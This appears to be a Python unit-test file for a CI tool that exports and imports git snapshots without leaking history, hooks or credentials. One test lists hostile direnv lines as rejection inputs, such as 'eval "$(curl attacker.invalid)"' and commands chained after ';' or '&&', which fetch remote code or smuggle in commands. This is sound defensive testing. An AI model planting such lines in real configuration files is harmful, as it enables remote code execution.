"""Real-Git transport tests; all repositories/data are disposable fixtures."""
from __future__ import annotations

import hashlib
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from desktop_ci import source


class SourceSnapshotTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(prefix='desktop-source-test-')
        self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name)
        self.repo = self.root / 'repo'
        self.repo.mkdir()
        source.git(self.repo, 'init', '--quiet', '--template=', '--initial-branch=fixture')
        source.git(self.repo, 'config', 'user.name', 'Snapshot Test')
        source.git(self.repo, 'config', 'user.email', 'test@example.invalid')
        (self.repo / 'pnpm-lock.yaml').write_text("lockfileVersion: '9.0'\n")
        (self.repo / 'historical-only.txt').write_text('historical-secret-fixture')
        self.commit('historical fixture')
        self.parent = source.git(self.repo, 'rev-parse', 'HEAD').decode().strip()
        self.old_blob = source.git(self.repo, 'rev-parse', 'HEAD:historical-only.txt').decode().strip()
        source.git(self.repo, 'rm', '--cached', '--quiet', 'historical-only.txt')
        (self.repo / 'historical-only.txt').unlink()
        (self.repo / 'README.md').write_text('current tracked snapshot\n')
        (self.repo / 'run.sh').write_text('#!/bin/sh\nexit 0\n')
        (self.repo / 'run.sh').chmod(0o755)
        (self.repo / 'readme-link').symlink_to('README.md')
        (self.repo / '.gitattributes').write_text('README.md export-ignore\n')
        self.commit('current fixture')
        self.sha = source.git(self.repo, 'rev-parse', 'HEAD').decode().strip()
        (self.repo / '.env.production').write_text('TOKEN=untracked-production-canary\n')
        source.git(self.repo, 'config', 'http.extraheader', 'AUTHORIZATION: credential-canary')
        self.bundle = self.root / 'bundle'
        self.destination = self.root / 'received'

    def commit(self, message):
        source.git(self.repo, 'add', '--all')
        source.git(self.repo, 'commit', '--quiet', '-m', message)

    TOGGLE = {f'export BEADS_SKIP_UPDATE_CHECK={value}' for value in ('true', 'false', '0', '1')}

    def export(self, **options):
        return source.export_snapshot(self.repo, self.sha, self.bundle, **options)

    def test_exact_sha_tree_modes_and_symlinks_without_history_or_credentials(self):
        # Dirty tracked contents must not leak into the selected committed tree.
        (self.repo / 'README.md').write_text('uncommitted edit\n')
        manifest = self.export()
        result = source.import_snapshot(self.bundle, self.destination, self.sha)
        self.assertEqual(result, manifest)
        self.assertEqual(source.git(self.destination, 'rev-parse', 'HEAD').decode().strip(), self.sha)
        self.assertEqual((self.destination / 'README.md').read_text(), 'current tracked snapshot\n')
        self.assertTrue((self.destination / 'run.sh').stat().st_mode & 0o111)
        self.assertEqual(os.readlink(self.destination / 'readme-link'), 'README.md')
        self.assertFalse((self.destination / '.env.production').exists())
        self.assertFalse((self.destination / 'historical-only.txt').exists())
        self.assertNotIn('credential-canary', (self.destination / '.git/config').read_text())
        self.assertFalse((self.destination / '.git/hooks').exists())
        for oid in (self.parent, self.old_blob):
            with self.assertRaises(source.SnapshotError):
                source.git(self.destination, 'cat-file', '-e', oid)
        self.assertEqual(source.git(self.destination, 'status', '--porcelain'), b'')
        self.assertEqual((self.destination / '.git/shallow').read_text(), self.sha + '\n')

    def test_pack_corruption_rejected_before_creating_destination(self):
        self.export()
        with (self.bundle / 'source.pack').open('ab') as target:
            target.write(b'corruption')
        with self.assertRaisesRegex(source.SnapshotError, 'integrity'):
            source.import_snapshot(self.bundle, self.destination, self.sha)
        self.assertFalse(self.destination.exists())

    def test_request_sha_mismatch_rejected(self):
        self.export()
        with self.assertRaisesRegex(source.SnapshotError, 'controller'):
            source.import_snapshot(self.bundle, self.destination, self.parent)
        self.assertFalse(self.destination.exists())

    def test_existing_destination_is_not_modified(self):
        self.export()
        self.destination.mkdir()
        (self.destination / 'preserve').write_text('user-owned fixture')
        with self.assertRaises(FileExistsError):
            source.import_snapshot(self.bundle, self.destination, self.sha)
        self.assertEqual(list(self.destination.iterdir()), [self.destination / 'preserve'])

    def test_existing_export_is_not_overwritten(self):
        self.bundle.mkdir()
        (self.bundle / 'preserve').write_text('keep')
        with self.assertRaises(FileExistsError):
            self.export()
        self.assertEqual(list(self.bundle.iterdir()), [self.bundle / 'preserve'])

    def test_tracked_environment_file_refused_before_export(self):
        self.commit('accidentally tracked env fixture')
        self.sha = source.git(self.repo, 'rev-parse', 'HEAD').decode().strip()
        with self.assertRaisesRegex(source.SnapshotError, 'environment'):
            self.export()
        self.assertFalse(self.bundle.exists())

    def test_explicit_env_example_is_allowed(self):
        # Remove only the disposable test canary from the index input.
        (self.repo / '.env.production').unlink()
        (self.repo / '.env.example').write_text('FAKE_SETTING=example\n')
        self.commit('documented fixture')
        self.sha = source.git(self.repo, 'rev-parse', 'HEAD').decode().strip()
        self.export()
        source.import_snapshot(self.bundle, self.destination, self.sha)
        self.assertTrue((self.destination / '.env.example').is_file())

    def test_known_direnv_loader_transfers_without_loading_a_live_environment(self):
        (self.repo / '.env.production').unlink()
        (self.repo / '.envrc').write_text('# Tool activation only\nuse "mise" # canonical loader\ndotenv_if_exists ".env.local"\n')
        self.commit('direnv loader fixture')
        self.sha = source.git(self.repo, 'rev-parse', 'HEAD').decode().strip()
        self.export()
        source.import_snapshot(self.bundle, self.destination, self.sha)
        self.assertTrue((self.destination / '.envrc').is_file())

    def test_project_admitted_toggle_is_source_not_a_general_export_exception(self):
        for value in ('true', 'false', '0', '1'):
            self.assertTrue(source.safe_loader_line(f'export BEADS_SKIP_UPDATE_CHECK="{value}" # fixture', self.TOGGLE))
            self.assertFalse(source.safe_loader_line(f'export BEADS_SKIP_UPDATE_CHECK="{value}"'))  # not by default
        (self.repo / '.env.production').unlink()
        (self.repo / '.envrc').write_text('export BEADS_SKIP_UPDATE_CHECK=true\n')
        self.commit('reviewed nonsecret legacy toggle fixture')
        self.sha = source.git(self.repo, 'rev-parse', 'HEAD').decode().strip()
        with self.assertRaisesRegex(source.SnapshotError, 'direnv loader'):
            self.export()  # the project's config did not admit it
        shutil.rmtree(self.bundle, ignore_errors=True)
        self.export(envrc_allow=self.TOGGLE)
        source.import_snapshot(self.bundle, self.destination, self.sha, envrc_allow=self.TOGGLE)
        self.assertEqual((self.destination / '.envrc').read_text(), 'export BEADS_SKIP_UPDATE_CHECK=true\n')

    def test_loader_tokenizer_does_not_accept_shell_commands_or_inline_values(self):
        for line in ('use mise; curl attacker.invalid', 'export TOKEN=synthetic',
                     'use mise#; curl attacker.invalid', 'use mise\\ #; curl attacker.invalid',
                     'export BEADS_SKIP_UPDATE_CHECK=synthetic-secret',
                     'export BEADS_SKIP_UPDATE_CHECK=true#; curl attacker.invalid',
                     'export BEADS_SKIP_UPDATE_CHECK=$(echo true)',
                     'export OTHER_TOOL_TOGGLE=true',
                     'eval "$(curl attacker.invalid)"', 'dotenv_if_exists .env && echo injected'):
            with self.subTest(line=line):
                self.assertFalse(source.safe_loader_line(line, self.TOGGLE))

    def test_direnv_inline_values_are_refused(self):
        (self.repo / '.env.production').unlink()
        (self.repo / '.envrc').write_text('export INLINE_CREDENTIAL=synthetic-canary\n')
        self.commit('unsafe direnv fixture')
        self.sha = source.git(self.repo, 'rev-parse', 'HEAD').decode().strip()
        with self.assertRaisesRegex(source.SnapshotError, 'direnv loader'):
            self.export()
        self.assertFalse(self.bundle.exists())

    def test_duplicate_manifest_field_refused(self):
        self.export()
        path = self.bundle / 'manifest.json'
        path.write_text(path.read_text().replace('{', '{"schema":1,', 1))
        with self.assertRaisesRegex(source.SnapshotError, 'Duplicate'):
            source.import_snapshot(self.bundle, self.destination, self.sha)

    def test_boolean_size_is_not_accepted_as_integer(self):
        self.export()
        path = self.bundle / 'manifest.json'
        manifest = json.loads(path.read_text())
        manifest['pack_bytes'] = True
        path.write_text(json.dumps(manifest))
        with self.assertRaisesRegex(source.SnapshotError, 'pack_bytes'):
            source.import_snapshot(self.bundle, self.destination, self.sha)

    def test_extra_historical_object_is_detected_even_with_matching_pack_hash(self):
        manifest = self.export()
        objects = source.tree_objects(self.repo, self.sha) | {self.sha, self.old_blob}
        packed = source.git(self.repo, 'pack-objects', '--stdout', '--threads=1', '--window=0',
                            data=('\n'.join(sorted(objects)) + '\n').encode())
        (self.bundle / 'source.pack').write_bytes(packed)
        manifest.update(pack_bytes=len(packed), pack_sha256=hashlib.sha256(packed).hexdigest(),
                        object_count=len(objects))
        (self.bundle / 'manifest.json').write_text(json.dumps(manifest))
        with self.assertRaisesRegex(source.SnapshotError, 'history|extra'):
            source.import_snapshot(self.bundle, self.destination, self.sha)

    def test_invalid_revision_cannot_be_a_git_option(self):
        with self.assertRaisesRegex(source.SnapshotError, 'full lowercase'):
            source.export_snapshot(self.repo, '--all', self.bundle)
        self.assertFalse(self.bundle.exists())

    def test_cli_rejects_malformed_manifest_with_nonzero_status(self):
        self.export()
        for malformed in ('not-json', '[' * 1200 + ']' * 1200):
            (self.bundle / 'manifest.json').write_text(malformed)
            result = subprocess.run([sys.executable, str(Path(source.__file__)), 'import',
                                     '--bundle', str(self.bundle), '--destination', str(self.destination),
                                     '--commit', self.sha], capture_output=True, text=True, timeout=10)
            with self.subTest(size=len(malformed)):
                self.assertEqual(result.returncode, 1)
                self.assertIn('Source snapshot refused:', result.stderr)
                self.assertNotIn('Traceback', result.stderr)
                self.assertEqual(result.stdout, '')


class LockfileTests(unittest.TestCase):
    def test_the_lockfile_is_the_projects_choice(self):
        with tempfile.TemporaryDirectory(prefix='desktop-lock-test-') as temp:
            repo = Path(temp) / 'repo'
            repo.mkdir()
            source.git(repo, 'init', '--quiet', '--template=', '--initial-branch=fixture')
            source.git(repo, 'config', 'user.name', 'Lock Test')
            source.git(repo, 'config', 'user.email', 'test@example.invalid')
            (repo / 'uv.lock').write_text('version = 1\n')
            source.git(repo, 'add', '--all')
            source.git(repo, 'commit', '--quiet', '-m', 'fixture')
            sha = source.git(repo, 'rev-parse', 'HEAD').decode().strip()
            with self.assertRaisesRegex(source.SnapshotError, 'pnpm-lock.yaml is required'):
                source.export_snapshot(repo, sha, Path(temp) / 'a')
            manifest = source.export_snapshot(repo, sha, Path(temp) / 'b', lockfile='uv.lock')
            self.assertEqual(manifest['lock_sha256'], hashlib.sha256(b'version = 1\n').hexdigest())
            self.assertEqual(source.committed_file(repo, sha, 'uv.lock'), b'version = 1\n')
            self.assertIsNone(source.committed_file(repo, sha, '.desktop-ci.toml'))


if __name__ == '__main__':
    unittest.main()
